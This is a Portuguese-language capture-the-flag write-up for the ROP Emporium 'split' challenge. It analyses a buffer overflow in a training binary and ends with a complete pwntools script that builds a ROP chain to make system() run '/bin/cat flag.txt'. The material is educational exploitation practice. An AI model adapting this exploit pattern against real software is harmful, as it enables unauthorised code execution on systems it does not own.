# Write-up: split — ROP Emporium

**Desafio:** split (ROP Emporium, 2ª etapa)\
**Categoria:** Exploração binária (Return-Oriented Programming)\
**Arquitetura:** x86\_64

## Introdução

O desafio “split” corresponde à segunda etapa da plataforma ROP Emporium e tem como propósito introduzir o conceito de Return-Oriented Programming (ROP). Diferentemente de desafios anteriores, o binário não permite a execução direta de código arbitrário na stack, de modo que é necessária a construção de uma cadeia de retornos (ROP chain) a partir de instruções já presentes no próprio executável.

## Análise Inicial do Binário

A primeira etapa da análise consistiu em verificar as proteções de segurança aplicadas ao binário, por meio da ferramenta `checksec`:

```
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH   Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   70 Symbols     No    0               3               ./split
```

Para os fins deste write-up, a proteção relevante é o **NX (No-eXecute)**, que se encontra habilitada. Essa proteção impede a execução de código diretamente a partir da stack, de modo que não é possível simplesmente injetar um shellcode e redirecionar a execução para ele. É justamente essa restrição que motiva o emprego da técnica de ROP.

## Análise da Função main()

Com o auxílio do Ghidra, foi realizada a descompilação da função `main`:

```c
undefined8 main(void)
{
  setvbuf(stdout,(char *)0x0,2,0);
  puts("split by ROP Emporium");
  puts("x86_64\n");
  pwnme();
  puts("\nExiting");
  return 0;
}
```

A função `main` apenas exibe mensagens de identificação do desafio e delega o comportamento principal à função `pwnme()`.

## Análise da Função pwnme()

A descompilação de `pwnme()` revelou o seguinte código:

```c
void pwnme(void)
{
  undefined1 local_28 [32];
  
  memset(local_28,0,0x20);
  puts("Contriving a reason to ask user for data...");
  printf("> ");
  read(0,local_28,0x60);
  puts("Thank you!");
  return;
}
```

Observa-se que o buffer local `local_28` possui 32 bytes (0x20), porém a chamada `read(0, local_28, 0x60)` permite a leitura de até 96 bytes (0x60) de entrada. Essa discrepância caracteriza uma vulnerabilidade de buffer overflow, permitindo a sobrescrita de regiões da stack além dos limites do buffer, incluindo o endereço de retorno da função.

## Ausência de Função Dedicada à Flag

Diferentemente de outros desafios , o binário “split” não possui uma função dedicada à exibição da flag. Entretanto, uma análise mais aprofundada revelou a existência da função `usefulFunction()`:

```c
void usefulFunction(void)
{
  system("/bin/ls");
  return;
}
```

Essa função realiza uma chamada a `system("/bin/ls")`. Embora não conduza diretamente à flag, sua presença evidencia que o binário possui uma chamada à função `system`, bem como instruções que podem ser reaproveitadas na construção do exploit.

## Estratégia de Exploração: Return-Oriented Programming

Com o NX habilitado, não é possível executar código arbitrário diretamente a partir da stack. A alternativa adotada foi a técnica de Return-Oriented Programming (ROP), que consiste em reaproveitar pequenos trechos de instruções já existentes no binário — denominados gadgets — encadeando-os de modo a controlar o fluxo de execução e obter o comportamento desejado, sem a necessidade de injetar código novo.

Para a construção da cadeia de ROP neste desafio, foram necessários três elementos:

1. Um gadget `pop rdi ; ret`, utilizado para controlar o primeiro argumento de uma chamada de função, conforme a convenção de chamada do x86\_64 (System V ABI), na qual o primeiro argumento é passado pelo registrador RDI.
2. O endereço de uma string contendo o comando a ser executado por `system`.
3. O endereço da chamada à função `system`.

## Identificação dos Gadgets e Endereços

### Gadget pop rdi ; ret

A busca por gadgets utilizáveis foi realizada com a ferramenta ROPgadget:

```
ROPgadget --binary ./split | grep -F "pop rdi"
0x00000000004007c3 : pop rdi ; ret
```

O gadget localizado no endereço `0x4007c3` permite retirar um valor da stack e carregá-lo no registrador RDI, retornando em seguida — comportamento necessário para definir o argumento da função `system`.

### String de comando

Em vez de depender da string `/bin/ls`, já referenciada por `usefulFunction()`, buscou-se uma string mais vantajosa para a obtenção da flag. Com o auxílio da ferramenta rabin2 (parte do framework radare2), foi possível localizar a string `/bin/cat flag.txt` presente no binário:

```
rabin2 -z ./split | grep -F "/bin/cat flag.txt"
6   0x00001060 0x00601060 17  18   .data   ascii /bin/cat flag.txt
```

O endereço `0x601060` corresponde à localização dessa string na seção de dados do binário.

### Endereço da chamada a system

Por meio da análise no Ghidra, foi obtido o endereço `0x40074b`, correspondente à chamada da função `system` dentro do binário.

## Construção da ROP Chain

De posse dos três endereços, a cadeia de ROP foi estruturada da seguinte forma: após o preenchimento do buffer até o endereço de retorno, insere-se o endereço do gadget `pop rdi ; ret`, seguido do endereço da string `/bin/cat flag.txt` (que será carregado em RDI) e, por fim, o endereço da chamada a `system`.

```
Stack (após o overflow):

+--------------------------+
| "A" x 40 (padding)       |  -> preenche o buffer até o endereço de retorno
+--------------------------+
| endereço pop rdi ; ret    |  -> 0x4007c3
+--------------------------+
| endereço "/bin/cat flag" |  -> 0x601060 (retirado da stack e colocado em RDI)
+--------------------------+
| endereço system          |  -> 0x40074b (executado com RDI apontando para a string)
+--------------------------+
```

Dessa forma, ao retornar de `pwnme()`, o fluxo de execução passa primeiro pelo gadget, que carrega o endereço da string em RDI, e em seguida desvia para `system`, que executa o comando `/bin/cat flag.txt`.

## Exploit Final

O offset de 40 bytes necessário para alcançar o endereço de retorno foi determinado a partir do tamanho do buffer somado aos demais valores da stack. Com os três endereços identificados, foi desenvolvido o seguinte script, utilizando a biblioteca pwntools:

```python
from pwn import *

context.arch = "amd64"

p = process("./split")

# Offset até o endereço de retorno
offset = 40

# Endereços encontrados na análise
pop_rdi = 0x4007c3
bin_cat = 0x601060
system_call = 0x40074b

# Construção da ROP Chain
payload = b"A" * offset
payload += p64(pop_rdi)
payload += p64(bin_cat)
payload += p64(system_call)

# Envio do exploit
p.sendlineafter(b"> ", payload)

p.interactive()
```

## Resultado

A execução do script preencheu o buffer com o padding necessário, seguido da cadeia de ROP construída. Ao retornar de `pwnme()`, o fluxo de execução foi desviado conforme planejado, resultando na execução do comando `/bin/cat flag.txt` e na exibição da flag do desafio.

## Conclusão

O desafio “split” demonstra, de forma didática, a técnica de Return-Oriented Programming como resposta à proteção NX. Na ausência de uma função dedicada à exibição da flag, foi possível, ainda assim, alcançar o objetivo combinando um gadget de controle de registrador, uma string já presente no binário e uma chamada de função existente — evidenciando como fragmentos de código legítimo podem ser reaproveitados para contornar restrições de execução impostas pelo sistema.
